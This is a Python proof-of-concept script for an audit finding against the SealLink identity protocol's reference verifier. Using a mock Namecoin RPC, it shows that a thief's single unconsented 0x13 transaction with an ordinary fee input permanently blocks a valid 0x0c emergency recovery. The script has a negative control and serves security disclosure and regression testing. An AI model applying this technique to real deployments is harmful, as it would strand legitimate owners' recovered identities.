#!/usr/bin/env python3
"""PoC B-03 [BLOCKER]: D21-FIX-12 + D21-FIX-27(a) Second-Order Regression — One Standard Mainnet
Unconsented 0x13 With an Ordinary Fee Input Permanently Bricks ColdNamecoinObserver -> Tier1Verifier
(ORIGIN_STATUS_INCOMPLETE), Permanently Killing 0x0c Emergency Recovery!

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  tools/nc_rpc_adapter.py:2238-2351 (_resolve_actionable_tracked_0x13)
  + tools/seallink_verifier.py:6692-6774 (_validate_0x13_onchain)

To stop unconsented 0x13 floods from exhausting ColdNamecoinObserver's Step 4b discovery cap
(R20-6 H-08 / R20-5 H-5), D21-FIX-27(a) made `_resolve_actionable_tracked_0x13` skip fetching
`b2_name` and `b2_reg_txid` whenever a tracked 0x13 lacks a valid `T_offer` consent input.
Meanwhile, `Tier1Verifier._validate_0x13_onchain` (lines 6695-6739) ONLY treats an unconsented 0x13
as inert when `non_b1_inputs` is EMPTY (`len == 0`)!

When a P_1 thief (the exact adversary ADR-021 and 0x0c recovery exist to defeat) broadcasts ONE
standard mainnet P2WPKH 0x13 transaction on B_1 (`id/alice`) spending:
  - input 0: B_1 (`id/alice`), AND
  - input 1: ONE ordinary wallet fee-funding P2WPKH UTXO (`fee_tx:0`, materialized by the observer!),
and pointing `b2_reg` at ANY healthy confirmed SegWit stranger `NAME_FIRSTUPDATE` (`id/stranger`):
  1. `ColdNamecoinObserver` sees input 1 is a plain non-name fee UTXO -> skips fetching `id/stranger`
     and `b2_reg_txid`, returning a healthy `ChainView` (`node_reachable=True`).
  2. `Tier1Verifier._validate_0x13_onchain` sees `len(non_b1_inputs) == 1 > 0`, looks up `b2_nrec`
     (missing -> `None`), hits line 6709-6739 (`return None, True`), and fails closed with
     **`ORIGIN_STATUS_INCOMPLETE` FOREVER** — even AFTER Alice + Arbiter execute and mature a valid
     0x0c emergency recovery to `id/alice-rec`!
  3. Worse: even if `b2_reg_txid` WERE present in `chain.raw["txs"]`, lines 6719-6739 STILL fall
     through to `return None, True` because `id/stranger` is a valid UTF-8 `NAME_FIRSTUPDATE`!

Runs through the REAL `ColdNamecoinObserver.observe_origin` -> `Tier1Verifier.verify_origin_and_status`
pipeline with strict Draft 2020-12 JSON Schema validation (`enforce_schemas=True, require_jsonschema=True`).
Includes explicit POSITIVE EXPLOIT ASSERTION and NEGATIVE CONTROL.
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from nc_rpc_adapter import ColdNamecoinObserver
from seallink_verifier import ChainView, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def rpc_tx(
    txid: str,
    height: int,
    block_time: int,
    tip_h: int,
    vin: list[dict[str, Any]],
    vout: list[dict[str, Any]],
    version: int = 2,
) -> dict[str, Any]:
    return {
        "txid": txid,
        "hash": txid,
        "version": version,
        "size": 250,
        "vsize": 180,
        "locktime": 0,
        "vin": vin,
        "vout": vout,
        "blockhash": bh(height),
        "confirmations": tip_h - height + 1,
        "blocktime": block_time,
        "time": block_time,
    }


def vout_entry(n: int, spk_hex: str, value: float = 0.0001) -> dict[str, Any]:
    return {"value": value, "n": n, "scriptPubKey": {"hex": spk_hex}}


def vin_entry(prev_txid: str, prev_vout: int, witness: list[str]) -> dict[str, Any]:
    return {"txid": prev_txid, "vout": prev_vout, "scriptSig": {"hex": ""}, "txinwitness": witness, "sequence": 0xFFFFFFFF}


class MockRPC:
    """Minimal Namecoin Core v28.0 JSON-RPC mock implementing every method ColdNamecoinObserver calls."""

    def __init__(self, *, include_unconsented_0x13: bool) -> None:
        self.tip_h = 750000
        self.now = 1770000000
        self.btimes = {h: self.now - (self.tip_h - h) * 600 for h in range(748000, self.tip_h + 1)}
        self.txs: dict[str, dict[str, Any]] = {}
        self.txouts: dict[tuple[str, int], dict[str, Any]] = {}
        self.name_history: dict[str, list[dict[str, Any]]] = {}
        self.name_show: dict[str, dict[str, Any]] = {}
        self.blocks_txs: dict[str, list[str]] = {}

        # Keys
        self.k_gov_o = kp("gov-owner")
        self.k_gov_c = kp("gov-cred")
        self.k_alice_1 = kp("alice-b1-stolen")
        self.k_alice_2 = kp("alice-b2-rec")
        self.k_alice_init = kp("alice-init-xonly")
        self.k_disp = kp("alice-disposer")
        self.k_arb = kp("alice-arbiter")
        self.k_status = kp("alice-status")
        self.k_bind = kp("alice-bind")
        self.k_stranger = kp("stranger-b2")
        self.k_fee = kp("thief-fee-utxo")

        # Recovery seal: both_of_2(disposer, arbiter) with canonical sorted keys
        rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(self.k_disp["cpk"], self.k_arb["cpk"])}
        rec_spk_b, rec_ws_b = sl.compile_script_policy(rec_pol)
        rec_spk = rec_spk_b.hex()
        rec_ws_hex = rec_ws_b.hex()

        # Plain funding UTXO (for NAME_NEW & fee inputs)
        tx_fund = h32("fund")
        self._add_tx(
            rpc_tx(
                tx_fund,
                748000,
                self.btimes[748000],
                self.tip_h,
                [{"coinbase": "01020304", "sequence": 0xFFFFFFFF}],
                [
                    vout_entry(0, self.k_gov_o["spk"], 1.0),
                    vout_entry(1, self.k_alice_1["spk"], 1.0),
                    vout_entry(2, self.k_alice_2["spk"], 1.0),
                    vout_entry(3, self.k_fee["spk"], 1.0),
                    vout_entry(4, self.k_stranger["spk"], 1.0),
                ],
            )
        )

        # 1. Origin certifier id/gov (self-funded NAME_NEW -> NAME_FIRSTUPDATE)
        gov_new = h32("gov-new")
        gov_reg = h32("gov-reg")
        gov_val = {"link": {"cred": self.k_gov_c["xonly"]}}
        gov_val_b = json.dumps(gov_val, separators=(",", ":"), sort_keys=True).encode()
        gov_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_gov_o["spk"]), hash20=b"\xaa" * 20).hex()
        gov_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_gov_o["spk"]), name=b"id/gov", rand=b"\x01" * 20, value=gov_val_b).hex()
        self._add_tx(rpc_tx(gov_new, 748050, self.btimes[748050], self.tip_h, [vin_entry(tx_fund, 0, [DUMMY_DER, self.k_gov_o["cpk"]])], [vout_entry(0, gov_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(gov_reg, 748100, self.btimes[748100], self.tip_h, [vin_entry(gov_new, 0, [DUMMY_DER, self.k_gov_o["cpk"]])], [vout_entry(0, gov_reg_spk)], version=0x7100))
        self._add_name_event("id/gov", gov_reg, 0, 748100, gov_val_b.decode(), is_tip=True)

        # 2. Alice's initial name id/alice (B_1)
        a1_new = h32("alice1-new")
        a1_reg = h32("alice1-reg")
        a1_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_alice_1["spk"]), hash20=b"\xbb" * 20).hex()

        # Origin seals (binding_seal, status_seal, recovery_seal)
        seals_tx = h32("alice-seals")
        self._add_tx(
            rpc_tx(
                seals_tx,
                748120,
                self.btimes[748120],
                self.tip_h,
                [vin_entry(tx_fund, 0, [DUMMY_DER, self.k_gov_o["cpk"]])],
                [
                    vout_entry(0, self.k_bind["spk"]),
                    vout_entry(1, self.k_status["spk"]),
                    vout_entry(2, rec_spk),
                ],
            )
        )

        # Origin object + 0x09 anchor
        self.gov_reg_op = {"txid": gov_reg, "vout": 0}
        self.a1_reg_op = {"txid": a1_reg, "vout": 0}
        origin_payload = {
            "type": "seallink-origin/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_class": "person",
            "issuer": {
                "name": "id/gov",
                "registration": self.gov_reg_op,
                "owner_policy": self.k_gov_o["owner_pol"],
                "role_policy": self.k_gov_c["role_pol"],
            },
            "request_sha256": h32("alice-req"),
            "subject_initial_key": self.k_alice_init["xonly"],
            "binding_seal": {"txid": seals_tx, "vout": 0, "script_policy": self.k_bind["owner_pol"]},
            "status_seal": {"txid": seals_tx, "vout": 1, "script_policy": self.k_status["owner_pol"]},
            "claims": {"intended_name": "id/alice", "intended_owner_policy": self.k_alice_1["owner_pol"]},
            "name_recovery": {
                "mode": "dual_party_delayed",
                "disposer_pk": self.k_disp["cpk"],
                "arbiter_pk": self.k_arb["cpk"],
                "delay_blocks": 144,
                "recovery_seal": {"txid": seals_tx, "vout": 2, "script_policy": rec_pol},
            },
        }
        self.origin_env = sign_env(origin_payload, self.k_gov_c)
        self.oid = sl.object_id(origin_payload)
        orig_anc = h32("alice-orig-0x09")
        self._add_tx(
            rpc_tx(
                orig_anc,
                748130,
                self.btimes[748130],
                self.tip_h,
                [vin_entry(tx_fund, 0, [DUMMY_DER, self.k_gov_o["cpk"]])],
                [vout_entry(0, sl.encode_opreturn(0x09, sl.content_addr(self.origin_env)).hex(), 0.0)],
            )
        )

        # Register B_1 (`id/alice`) binding link.origin = oid
        a1_val = {"link": {"origin": self.oid}}
        a1_val_b = json.dumps(a1_val, separators=(",", ":"), sort_keys=True).encode()
        a1_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_alice_1["spk"]), name=b"id/alice", rand=b"\x02" * 20, value=a1_val_b).hex()
        self._add_tx(rpc_tx(a1_new, 748140, self.btimes[748140], self.tip_h, [vin_entry(tx_fund, 1, [DUMMY_DER, self.k_alice_1["cpk"]])], [vout_entry(0, a1_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(a1_reg, 748150, self.btimes[748150], self.tip_h, [vin_entry(a1_new, 0, [DUMMY_DER, self.k_alice_1["cpk"]])], [vout_entry(0, a1_reg_spk)], version=0x7100))
        self._add_name_event("id/alice", a1_reg, 0, 748150, a1_val_b.decode(), is_tip=not include_unconsented_0x13)

        # Bind origin to B_1 via 78-byte self-describing 0x0c frame on binding_seal spend
        b1_obj = {
            "type": "seallink-name-binding/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_id": self.oid,
            "seq": 1,
            "binding_mode": "initial",
            "name": "id/alice",
            "registration": self.a1_reg_op,
            "owner_policy": self.k_alice_1["owner_pol"],
        }
        b1_id = sl.object_id(b1_obj)
        bind_tx = h32("alice-bind-0x0c")
        bind_frame = sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=a1_reg, reg_vout=0).hex()
        self._add_tx(
            rpc_tx(
                bind_tx,
                748160,
                self.btimes[748160],
                self.tip_h,
                [vin_entry(seals_tx, 0, [DUMMY_DER, self.k_bind["cpk"]])],
                [vout_entry(0, bind_frame, 0.0)],
            )
        )

        # 3. Healthy confirmed SegWit stranger name `id/stranger` (completely unrelated to Alice!)
        st_new = h32("stranger-new")
        st_reg = h32("stranger-reg")
        st_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_stranger["spk"]), hash20=b"\xcc" * 20).hex()
        st_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_stranger["spk"]), name=b"id/stranger", rand=b"\x03" * 20, value=b"{}").hex()
        self._add_tx(rpc_tx(st_new, 748200, self.btimes[748200], self.tip_h, [vin_entry(tx_fund, 4, [DUMMY_DER, self.k_stranger["cpk"]])], [vout_entry(0, st_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(st_reg, 748210, self.btimes[748210], self.tip_h, [vin_entry(st_new, 0, [DUMMY_DER, self.k_stranger["cpk"]])], [vout_entry(0, st_reg_spk)], version=0x7100))
        self._add_name_event("id/stranger", st_reg, 0, 748210, "{}", is_tip=True)

        # 4. ATTACK: P_1 thief broadcasts ONE standard mainnet SegWit unconsented 0x13 on id/alice
        #    spending id/alice + ONE ordinary wallet fee UTXO (tx_fund:3), pointing b2_reg at id/stranger!
        if include_unconsented_0x13:
            tx_0x13 = h32("thief-unconsented-0x13")
            a1_upd_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(self.k_alice_1["spk"]), name=b"id/alice", value=b"{}").hex()
            frame_0x13 = sl.encode_opreturn(0x13, self.oid, b2_reg_txid_hex=st_reg, b2_reg_vout=0, delay_blocks=144).hex()
            self._add_tx(
                rpc_tx(
                    tx_0x13,
                    748300,
                    self.btimes[748300],
                    self.tip_h,
                    [
                        vin_entry(a1_reg, 0, [DUMMY_DER, self.k_alice_1["cpk"]]),
                        vin_entry(tx_fund, 3, [DUMMY_DER, self.k_fee["cpk"]]),  # Ordinary wallet fee input!
                    ],
                    [
                        vout_entry(0, a1_upd_spk),
                        vout_entry(1, frame_0x13, 0.0),
                    ],
                    version=0x7100,
                )
            )
            self._add_name_event("id/alice", tx_0x13, 0, 748300, "{}", is_tip=True)

        # 5. Alice + Arbiter execute VALID 0x0c emergency recovery to id/alice-rec (`B_2`) at h=748500
        #    (matures at h_promo = 748500 + 144 = 748644; current tip = 750000 >> 748644!)
        a2_new = h32("alice2-new")
        a2_reg = h32("alice2-reg")
        a2_val = {"link": {"origin": self.oid}}
        a2_val_b = json.dumps(a2_val, separators=(",", ":"), sort_keys=True).encode()
        a2_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_alice_2["spk"]), hash20=b"\xdd" * 20).hex()
        a2_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_alice_2["spk"]), name=b"id/alice-rec", rand=b"\x04" * 20, value=a2_val_b).hex()
        self._add_tx(rpc_tx(a2_new, 748400, self.btimes[748400], self.tip_h, [vin_entry(tx_fund, 2, [DUMMY_DER, self.k_alice_2["cpk"]])], [vout_entry(0, a2_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(a2_reg, 748450, self.btimes[748450], self.tip_h, [vin_entry(a2_new, 0, [DUMMY_DER, self.k_alice_2["cpk"]])], [vout_entry(0, a2_reg_spk)], version=0x7100))
        self._add_name_event("id/alice-rec", a2_reg, 0, 748450, a2_val_b.decode(), is_tip=True)

        b2_obj = {
            "type": "seallink-name-binding/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_id": self.oid,
            "seq": 2,
            "binding_mode": "recovery",
            "name": "id/alice-rec",
            "registration": {"txid": a2_reg, "vout": 0},
            "owner_policy": self.k_alice_2["owner_pol"],
            "supersedes_binding_id": b1_id,
            "next_recovery_vout": 1,
            "next_recovery_policy": rec_pol,
        }
        b2_id = sl.object_id(b2_obj)
        tx_0x0c = h32("alice-0x0c-recovery")
        frame_0x0c = sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=a2_reg, reg_vout=0).hex()
        self._add_tx(
            rpc_tx(
                tx_0x0c,
                748500,
                self.btimes[748500],
                self.tip_h,
                [vin_entry(seals_tx, 2, ["", DUMMY_DER, DUMMY_DER, rec_ws_hex])],
                [vout_entry(0, frame_0x0c, 0.0), vout_entry(1, rec_spk)],
            )
        )

        self.spend_hints = {(seals_tx, 0): bind_tx, (seals_tx, 2): tx_0x0c}
        self.origin_bundle = {
            "origin": self.origin_env,
            "origin_anchor_txid": orig_anc,
            "name_binding": b1_obj,
            "name_binding_txid": bind_tx,
            "pending_recovery_binding": b2_obj,
            "recovery_txid": tx_0x0c,
        }

    def _add_tx(self, tx: dict[str, Any]) -> None:
        txid = tx["txid"]
        self.txs[txid] = tx
        self.blocks_txs.setdefault(tx["blockhash"], []).append(txid)
        for inp in tx["vin"]:
            if "txid" in inp:
                self.txouts.pop((inp["txid"], inp["vout"]), None)
        for out in tx["vout"]:
            self.txouts[(txid, out["n"])] = {"bestblock": bh(self.tip_h), "confirmations": tx["confirmations"], "value": out["value"], "scriptPubKey": out["scriptPubKey"]}

    def _add_name_event(self, name: str, txid: str, vout: int, height: int, value: str, *, is_tip: bool) -> None:
        ent = {"name": name, "value": value, "txid": txid, "vout": vout, "height": height, "expires_in": 36000 - (self.tip_h - height), "expired": False}
        self.name_history.setdefault(name, []).append(ent)
        if is_tip:
            self.name_show[name] = ent

    def __call__(self, method: str, *params: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": self.tip_h, "headers": self.tip_h, "bestblockhash": bh(self.tip_h), "initialblockdownload": False}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": self.tip_h}}
        if method == "getblockhash":
            h = int(params[0])
            if h == 0:
                return GENESIS
            if h in self.btimes:
                return bh(h)
            raise RuntimeError("error code: -8\nBlock height out of range")
        if method == "getblockheader":
            bhash = params[0]
            for h, t in self.btimes.items():
                if bh(h) == bhash:
                    return {"hash": bhash, "height": h, "time": t, "mediantime": t, "confirmations": self.tip_h - h + 1}
            raise RuntimeError("error code: -5\nBlock not found")
        if method == "getblock":
            bhash = params[0]
            for h, t in self.btimes.items():
                if bh(h) == bhash:
                    return {"hash": bhash, "height": h, "time": t, "tx": self.blocks_txs.get(bhash, [])}
            raise RuntimeError("error code: -5\nBlock not found")
        if method == "getrawtransaction":
            txid = params[0]
            if txid in self.txs:
                return self.txs[txid]
            raise RuntimeError("error code: -5\nNo such mempool or blockchain transaction.")
        if method == "getrawmempool":
            return []
        if method == "gettxout":
            return self.txouts.get((params[0], int(params[1])))
        if method == "name_show":
            name = params[0]
            if name in self.name_show:
                return self.name_show[name]
            raise RuntimeError("error code: -4\nname not found")
        if method == "name_history":
            name = params[0]
            if name in self.name_history:
                return self.name_history[name]
            raise RuntimeError("error code: -4\nname not found")
        raise RuntimeError(f"Unsupported RPC method: {method}")


def run_case(*, include_unconsented_0x13: bool) -> tuple[dict[str, Any] | None, str | None, dict[str, Any]]:
    rpc = MockRPC(include_unconsented_0x13=include_unconsented_0x13)
    obs = ColdNamecoinObserver(
        rpc,
        [("peer-1", rpc)],
        network="main",
        clock_mode="operational",
        credible_utc_interval_fn=lambda: (rpc.now - 5, rpc.now + 5),
    )
    cv_dict = obs.build_chain_view(
        wire_objects=[rpc.origin_bundle],
        extra_spend_hints=rpc.spend_hints,
    )
    v = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        trusted_origin_issuer_pins=[{"name": "id/gov", "registration": rpc.gov_reg_op}],
    )
    state, err = v.verify_origin_and_status(rpc.origin_bundle, ChainView(cv_dict))
    return state, err, cv_dict


def main() -> None:
    # -------------------------------------------------------------------------
    # NEGATIVE CONTROL: Without the single unconsented 0x13, ColdNamecoinObserver
    # -> Tier1Verifier cleanly recovers Alice's origin to id/alice-rec (seq=2)!
    # -------------------------------------------------------------------------
    st_neg, err_neg, cv_neg = run_case(include_unconsented_0x13=False)
    b_neg = st_neg.get("effective_binding", st_neg.get("binding")) if st_neg else None
    print(f"[NEGATIVE CONTROL] Without unconsented 0x13: err={err_neg} | active={b_neg['name'] if b_neg else None} | seq={b_neg.get('seq') if b_neg else None}")
    assert err_neg is None and st_neg is not None
    assert b_neg is not None and b_neg["name"] == "id/alice-rec" and b_neg["seq"] == 2

    # -------------------------------------------------------------------------
    # POSITIVE EXPLOIT: Adding ONE standard mainnet unconsented 0x13 on id/alice
    # spending id/alice + ONE ordinary wallet fee UTXO and naming healthy stranger
    # id/stranger permanently bricks ColdNamecoinObserver -> Tier1Verifier with
    # ORIGIN_STATUS_INCOMPLETE, permanently killing Alice's matured 0x0c recovery!
    # -------------------------------------------------------------------------
    st_exp, err_exp, cv_exp = run_case(include_unconsented_0x13=True)
    print(
        f"[POSITIVE EXPLOIT] With 1 unconsented 0x13 (+ ordinary fee input): "
        f"node_reachable={cv_exp.get('node_reachable')} | stranger_fetched={'id/stranger' in cv_exp.get('names', {})} | "
        f"verifier_err={err_exp} | state={st_exp}"
    )
    assert cv_exp.get("node_reachable") is True
    assert "id/stranger" not in cv_exp.get("names", {})
    assert err_exp == "ORIGIN_STATUS_INCOMPLETE" and st_exp is None
    print("B-03 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
